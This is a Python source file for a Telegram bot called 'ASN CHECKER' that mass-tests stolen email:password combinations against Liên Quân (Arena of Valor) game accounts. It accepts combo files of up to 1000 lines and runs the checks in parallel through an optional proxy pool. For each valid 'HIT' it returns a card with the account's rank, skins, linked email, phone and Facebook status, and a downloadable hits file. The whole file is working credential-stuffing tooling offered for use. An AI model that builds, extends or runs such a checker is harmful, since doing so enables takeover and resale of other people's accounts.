# -*- coding: utf-8 -*-
"""ASN CHECKER BOT — Telegram bot (long polling) + tiny web service for Render.

Env:
  BOT_TOKEN   (required)  token from @BotFather
  ADMIN_IDS   (optional)  comma separated telegram user ids allowed to use the bot
  WORKERS     (optional)  parallel checks, default 4
  DATA_DIR    (optional)  where results/cache are written, default ./data
  BOT_USERNAME(optional)  shown in the card footer, default @asn_checker_bot
"""
import os
import io
import re
import sys
import json
import time
import queue
import threading
import traceback
from concurrent.futures import ThreadPoolExecutor

import requests

BASE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, BASE)

import lqcore                     # noqa: E402
import render_card                # noqa: E402

TOKEN = os.environ.get("BOT_TOKEN", "").strip()
ADMIN_IDS = {int(x) for x in re.split(r"[,\s]+", os.environ.get("ADMIN_IDS", "")) if x.strip().isdigit()}
WORKERS = int(os.environ.get("WORKERS", "4") or 4)
PORT = int(os.environ.get("PORT", "8080") or 8080)
DATA_DIR = os.environ.get("DATA_DIR") or os.path.join(BASE, "data")
os.makedirs(DATA_DIR, exist_ok=True)
CARDS_DIR = os.path.join(DATA_DIR, "cards")
os.makedirs(CARDS_DIR, exist_ok=True)

API = f"https://api.telegram.org/bot{TOKEN}/" if TOKEN else ""
FILE_API = f"https://api.telegram.org/file/bot{TOKEN}/" if TOKEN else ""

# optional proxy pool: "ip:port:user:pass" entries separated by comma / newline
_PX = os.environ.get("PROXIES", "").strip()
if _PX:
    try:
        _px_file = os.path.join(DATA_DIR, "proxies.txt")
        with open(_px_file, "w", encoding="utf-8") as _fh:
            _fh.write(_PX.replace(",", "\n"))
        lqcore.load_proxies(_px_file)
        print(f"[proxy] {len(lqcore._proxy_list)} proxy loaded", flush=True)   # noqa: SLF001
    except Exception as _e:                                                  # noqa: BLE001
        print(f"[proxy] load failed: {_e}", flush=True)

_stats = {"started": time.time(), "checks": 0, "hits": 0, "dies": 0, "errors": 0}
_stats_lock = threading.Lock()
_user_jobs = {}
_jobs_lock = threading.Lock()
MAX_JOBS_PER_USER = 3


# ───────────────────────────── telegram helpers ────────────────────────────
def api(method, **params):
    for attempt in range(4):
        try:
            r = requests.post(API + method, data=params, timeout=70)
            data = r.json()
            if data.get("ok"):
                return data.get("result")
            desc = str(data.get("description", ""))
            if "retry after" in desc.lower():
                time.sleep(3 + attempt * 3)
                continue
            if r.status_code == 429 or data.get("error_code") == 429:
                time.sleep(3 + attempt * 3)
                continue
            print(f"[api] {method} -> {desc[:160]}", flush=True)
            return None
        except Exception as e:                       # noqa: BLE001
            print(f"[api] {method} error {e}", flush=True)
            time.sleep(1.5 + attempt * 2)
    return None


def send_text(chat_id, text, kb=None, reply_to=None, preview=False):
    params = dict(chat_id=chat_id, text=text[:4000], parse_mode="HTML",
                  disable_web_page_preview=str(not preview).lower())
    if kb:
        params["reply_markup"] = json.dumps(kb)
    if reply_to:
        params["reply_to_message_id"] = reply_to
    return api("sendMessage", **params)


def send_photo(chat_id, photo_bytes, caption="", reply_to=None):
    files = {"photo": ("card.jpg", photo_bytes, "image/jpeg")}
    data = {"chat_id": chat_id, "caption": caption[:1020], "parse_mode": "HTML"}
    if reply_to:
        data["reply_to_message_id"] = reply_to
    for attempt in range(3):
        try:
            r = requests.post(API + "sendPhoto", data=data, files=files, timeout=90)
            j = r.json()
            if j.get("ok"):
                return j.get("result")
            print(f"[sendPhoto] {str(j.get('description'))[:120]}", flush=True)
            if j.get("error_code") == 429:
                time.sleep(4)
                continue
            return None
        except Exception as e:                       # noqa: BLE001
            print(f"[sendPhoto] {e}", flush=True)
            time.sleep(2)
    return None


def send_document(chat_id, filename, payload, caption=""):
    files = {"document": (filename, payload, "application/octet-stream")}
    data = {"chat_id": chat_id, "caption": caption[:1000], "parse_mode": "HTML"}
    r = requests.post(API + "sendDocument", data=data, files=files, timeout=180)
    return r.json()


def get_file(path):
    try:
        r = requests.get(FILE_API + path, timeout=120)
        if r.status_code == 200:
            return r.content
    except Exception:                                # noqa: BLE001
        pass
    return None


# ─────────────────────────────── checking ──────────────────────────────────
def _job_slot(uid):
    with _jobs_lock:
        n = _user_jobs.get(uid, 0)
        if n >= MAX_JOBS_PER_USER:
            return False
        _user_jobs[uid] = n + 1
        return True


def _job_done(uid):
    with _jobs_lock:
        _user_jobs[uid] = max(0, _user_jobs.get(uid, 1) - 1)


def check_one(account, password):
    with _stats_lock:
        _stats["checks"] += 1
    try:
        r = lqcore.check_login(account, password, timeout=8, fetch_info=True)
    except Exception as e:                           # noqa: BLE001
        return {"account": account, "password": password, "status": "ERROR",
                "detail": f"{type(e).__name__}: {e}"}
    st = r.get("status")
    with _stats_lock:
        if st == "HIT":
            _stats["hits"] += 1
        elif st == "INVALID":
            _stats["dies"] += 1
        elif st in ("ERROR", "TIMEOUT"):
            _stats["errors"] += 1
    return r


def _caption_for(hit):
    sk = hit.get("aov_skins") or {}
    lines = [
        f"✅ <b>HIT</b>  <code>{_esc(hit.get('account'))}</code>",
        f"👤 <b>{_esc(hit.get('nickname') or hit.get('aov_name') or '-')}</b>"
        f"  ·  Lv {hit.get('aov_level') or '-'}",
    ]
    if hit.get("aov_rank"):
        st = hit.get("aov_rank_stars")
        lines.append(f"🏆 {_esc(hit['aov_rank'])}" + (f" · {st}★" if st else ""))
    row = []
    if hit.get("aov_server"):
        row.append(f"🌐 {_esc(hit['aov_server'])}")
    if hit.get("aov_matches"):
        row.append(f"🎮 {hit['aov_matches']} trận")
    if hit.get("aov_win_rate"):
        row.append(f"📈 {hit['aov_win_rate']}%")
    if row:
        lines.append("  ·  ".join(row))
    if sk:
        lines.append(f"🎨 <b>{sk.get('total_skins', 0)}</b> skin · "
                     f"SSS {sk.get('sss', 0)} · SS {sk.get('ss', 0)} · "
                     f"S+ {sk.get('s_plus', 0)} · Anime {sk.get('anime', 0)}")
    binds = []
    if hit.get("masked_email") or hit.get("email_verified"):
        binds.append("Mail")
    if hit.get("aov_prefill_mobile") or hit.get("masked_phone"):
        binds.append("SĐT")
    if hit.get("fb_linked") and str(hit["fb_linked"]).lower() not in ("no", "0", "false", ""):
        binds.append("FB")
    if binds:
        lines.append("🔗 " + " · ".join(binds))
    if str(hit.get("aov_banned", "NO")).upper() == "YES":
        lines.append("🚫 <b>BANNED</b>")
    lines.append(f"🆔 <code>{hit.get('uid')}</code>")
    return "\n".join(lines)[:1020]


def _esc(s):
    return (str(s or "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;"))


def deliver_hit(chat_id, hit, index=0, reply_to=None, with_photo=True, tag=""):
    """Send one HIT to the chat: card image (inline, visible on iOS) + text fallback."""
    card_path = None
    if with_photo:
        try:
            data = render_card.render_card(hit, index=index)
            name = f"card_{int(time.time())}_{abs(hash(hit.get('account', ''))) % 100000}.jpg"
            card_path = os.path.join(CARDS_DIR, name)
            with open(card_path, "wb") as fh:
                fh.write(data)
            send_photo(chat_id, data, _caption_for(hit), reply_to=reply_to)
        except Exception as e:                       # noqa: BLE001
            print(f"[card] {e}", flush=True)
            card_path = None
    if card_path is None:
        send_text(chat_id, _caption_for(hit), reply_to=reply_to)
    return card_path


def _status_text(r):
    st = r.get("status")
    acc = _esc(r.get("account"))
    if st == "INVALID":
        return f"❌ <code>{acc}</code> — DIE (sai mật khẩu / không tồn tại)"
    if st == "BANNED":
        return f"⛔ <code>{acc}</code> — BANNED"
    if st == "TIMEOUT":
        return f"⌛ <code>{acc}</code> — TIMEOUT, thử lại sau"
    detail = _esc((r.get("detail") or "")[:120])
    return f"⚠️ <code>{acc}</code> — {st} {detail}"


def job_single(chat_id, account, password, uid, reply_to=None, msg_id=None):
    if not _job_slot(uid):
        send_text(chat_id, "⏳ Bạn đang có 3 job chạy. Đợi xong rồi gửi tiếp nhé.")
        return
    try:
        api("sendChatAction", chat_id=chat_id, action="typing")
        r = check_one(account, password)
        if r.get("status") == "HIT":
            deliver_hit(chat_id, r, index=0, reply_to=reply_to)
        else:
            send_text(chat_id, _status_text(r), reply_to=reply_to)
    finally:
        _job_done(uid)


def job_combo(chat_id, combos, uid, reply_to=None, label="combo"):
    total = len(combos)
    if not _job_slot(uid):
        send_text(chat_id, "⏳ Bạn đang có 3 job chạy. Đợi xong rồi gửi tiếp nhé.")
        return
    try:
        send_text(chat_id, f"🔎 Bắt đầu check <b>{total}</b> acc ({_esc(label)}). "
                           f"Kết quả gửi dần, HIT sẽ có ảnh.")
        api("sendChatAction", chat_id=chat_id, action="typing")
        hits, dies, errs = [], 0, 0
        lock = threading.Lock()

        def work(pair):
            nonlocal dies, errs
            acc, pw = pair
            r = check_one(acc, pw)
            st = r.get("status")
            if st == "HIT":
                with lock:
                    hits.append(r)
                    idx = len(hits)
                deliver_hit(chat_id, r, index=idx, with_photo=idx <= 8)
            elif st == "INVALID":
                with lock:
                    dies += 1
            else:
                with lock:
                    errs += 1

        with ThreadPoolExecutor(max_workers=max(1, WORKERS)) as ex:
            list(ex.map(work, combos))

        if hits:
            payload = "\n\n".join(render_card.render_text(h) for h in hits).encode("utf-8-sig")
            send_text(chat_id, f"✅ Xong: <b>{len(hits)}</b> HIT / {total} acc "
                               f"(die {dies}, lỗi {errs}).")
            send_document(chat_id, "hits.txt", payload, caption=f"{len(hits)} acc HIT")
        else:
            send_text(chat_id, f"⚪ Xong: không có HIT / {total} acc (die {dies}, lỗi {errs}).")
    finally:
        _job_done(uid)


# ─────────────────────────────── commands ──────────────────────────────────
HELP = (
    "<b>ASN CHECKER · LIÊN QUÂN</b>\n\n"
    "Gửi theo 1 trong các cách:\n"
    "• <code>email:password</code>\n"
    "• <code>/check email password</code>\n"
    "• Gửi file <b>.txt</b> combo (mỗi dòng <code>user:pass</code>) → check hàng loạt\n\n"
    "Kết quả trả về: <b>ảnh card</b> (nick, rank, trận, skin grid) + text. "
    "Ảnh xem được ngay trên iOS.\n\n"
    "Lệnh:\n"
    "/check — check 1 acc\n"
    "/txt — lấy lại thông tin acc gần nhất dạng txt\n"
    "/json — dữ liệu thô acc gần nhất\n"
    "/img on|off — bật/tắt ảnh card\n"
    "/stats — thống kê bot\n"
    "/id — chat id của bạn\n"
    "/help — trợ giúp"
)

_last_hit = {}
_last_lock = threading.Lock()


def handle_message(msg):
    chat_id = msg["chat"]["id"]
    uid = msg.get("from", {}).get("id", chat_id)
    mid = msg.get("message_id")
    text = (msg.get("text") or "").strip()

    if ADMIN_IDS and uid not in ADMIN_IDS:
        send_text(chat_id, f"🔒 Bot riêng. Chat id của bạn: <code>{uid}</code>\n"
                           f"Thêm id này vào ADMIN_IDS để dùng.")
        return

    if msg.get("document"):
        doc = msg["document"]
        name = doc.get("file_name") or "combo.txt"
        if doc.get("file_size", 0) > 12 * 1024 * 1024:
            send_text(chat_id, "File lớn quá (giới hạn 12MB). Chia nhỏ giúp mình.")
            return
        send_text(chat_id, f"📥 Đang tải <code>{_esc(name)}</code>...")
        f = api("getFile", file_id=doc["file_id"]) or {}
        raw = get_file(f.get("file_path", "")) if f else None
        if not raw:
            send_text(chat_id, "Không tải được file, gửi lại giúp mình.")
            return
        txt = raw.decode("utf-8", errors="ignore")
        combos = []
        for line in txt.splitlines():
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            for sep in (":", "|", "\t", ";"):
                if sep in line:
                    a, _, p = line.partition(sep)
                    if a.strip() and p.strip():
                        combos.append((a.strip(), p.strip()))
                    break
            if len(combos) >= 1000:
                break
        if not combos:
            send_text(chat_id, "File không có dòng nào dạng <code>user:pass</code>.")
            return
        threading.Thread(target=job_combo, args=(chat_id, combos, uid, mid, name), daemon=True).start()
        return

    if not text:
        return

    if text.startswith("/start") or text.startswith("/help"):
        kb = {"keyboard": [[{"text": "📖 Hướng dẫn"}], [{"text": "📊 Thống kê"}]]}
        send_text(chat_id, HELP, kb=kb)
        return
    if text.startswith("/id") or text == "📖 Hướng dẫn":
        if text == "📖 Hướng dẫn":
            send_text(chat_id, HELP)
        else:
            send_text(chat_id, f"Chat id: <code>{uid}</code>")
        return
    if text.startswith("/stats") or text == "📊 Thống kê":
        up = int(time.time() - _stats["started"])
        send_text(chat_id,
                  f"📊 <b>Stats</b>\n"
                  f"Uptime: {up // 3600}h {(up % 3600) // 60}m\n"
                  f"Checks: {_stats['checks']}\n"
                  f"HIT: {_stats['hits']} · DIE: {_stats['dies']} · Lỗi: {_stats['errors']}")
        return
    if text.startswith("/img"):
        val = text[4:].strip().lower()
        with _last_lock:
            cur = _prefs.get(uid, {"img": True})
            cur["img"] = val not in ("off", "0", "no", "false")
            _prefs[uid] = cur
        send_text(chat_id, f"Ảnh card: {'BẬT' if cur['img'] else 'TẮT'}")
        return
    if text.startswith("/txt") or text.startswith("/json"):
        with _last_lock:
            hit = _last_hit.get(uid)
        if not hit:
            send_text(chat_id, "Chưa có acc HIT nào. Check trước đã.")
            return
        if text.startswith("/txt"):
            send_document(chat_id, "acc_info.txt",
                          render_card.render_text(hit).encode("utf-8-sig"),
                          caption="Thông tin acc HIT gần nhất")
        else:
            send_document(chat_id, "acc_info.json",
                          json.dumps(hit, ensure_ascii=False, indent=2).encode("utf-8"),
                          caption="JSON acc HIT gần nhất")
        return

    # /check a p  |  a:p
    body = text
    if body.startswith("/check"):
        body = body[6:].strip()
    pair = None
    m = re.match(r"^(\S+)[\s:|\t]+(\S+)$", body)
    if m:
        pair = (m.group(1), m.group(2))
    if not pair:
        send_text(chat_id, "Gửi dạng <code>email:password</code> hoặc /check email password nhé.")
        return
    threading.Thread(target=_run_single, args=(chat_id, pair[0], pair[1], uid, mid), daemon=True).start()


_prefs = {}


def _run_single(chat_id, acc, pw, uid, mid):
    if not _job_slot(uid):
        send_text(chat_id, "⏳ Bạn đang có 3 job chạy. Đợi xong rồi gửi tiếp nhé.")
        return
    try:
        api("sendChatAction", chat_id=chat_id, action="typing")
        r = check_one(acc, pw)
        if r.get("status") == "HIT":
            with _last_lock:
                _last_hit[uid] = r
            with _jobs_lock:
                pref = _prefs.get(uid, {"img": True}).get("img", True)
            deliver_hit(chat_id, r, index=1, reply_to=mid, with_photo=pref)
        else:
            send_text(chat_id, _status_text(r), reply_to=mid)
    except Exception:                                # noqa: BLE001
        traceback.print_exc()
        send_text(chat_id, "Có lỗi khi check, thử lại giúp mình.")
    finally:
        _job_done(uid)


# ─────────────────────────────── polling ───────────────────────────────────
def poll_loop():
    offset = 0
    print("[bot] polling started", flush=True)
    while True:
        try:
            r = requests.get(API + "getUpdates",
                             params={"offset": offset, "timeout": 45,
                                     "allowed_updates": json.dumps(["message"])},
                             timeout=60)
            data = r.json()
            if not data.get("ok"):
                print(f"[bot] getUpdates {data.get('description')}", flush=True)
                time.sleep(3)
                continue
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1
                msg = upd.get("message")
                if msg:
                    try:
                        handle_message(msg)
                    except Exception:                # noqa: BLE001
                        traceback.print_exc()
        except Exception as e:                       # noqa: BLE001
            print(f"[bot] poll error {e}", flush=True)
            time.sleep(3)


# ─────────────────────────── web (health) service ──────────────────────────
def serve_web():
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

    class H(BaseHTTPRequestHandler):
        def do_GET(self):                            # noqa: N802
            if self.path.startswith("/health"):
                body = json.dumps({
                    "ok": True, "bot": bool(TOKEN),
                    "uptime": int(time.time() - _stats["started"]),
                    "checks": _stats["checks"], "hits": _stats["hits"],
                }).encode()
                self.send_response(200)
                self.send_header("content-type", "application/json")
                self.send_header("content-length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)
                return
            html = ("<!doctype html><meta charset=utf-8><title>ASN CHECKER</title>"
                    "<body style='background:#0b0d12;color:#eef1f6;font-family:system-ui;"
                    "display:flex;height:100vh;align-items:center;justify-content:center'>"
                    "<div style='text-align:center'><h1 style='color:#e52e3e'>ASN CHECKER</h1>"
                    "<p>Bot đang chạy 24/7. Mở Telegram để sử dụng.</p></div>").encode()
            self.send_response(200)
            self.send_header("content-type", "text/html; charset=utf-8")
            self.send_header("content-length", str(len(html)))
            self.end_headers()
            self.wfile.write(html)

        def log_message(self, *a):
            return

    print(f"[web] listening on :{PORT}", flush=True)
    ThreadingHTTPServer(("0.0.0.0", PORT), H).serve_forever()


def main():
    if not TOKEN:
        print("BOT_TOKEN is not set", flush=True)
    threading.Thread(target=serve_web, daemon=True).start()
    if TOKEN:
        threading.Thread(target=poll_loop, daemon=True).start()
    while True:
        time.sleep(3600)


if __name__ == "__main__":
    main()
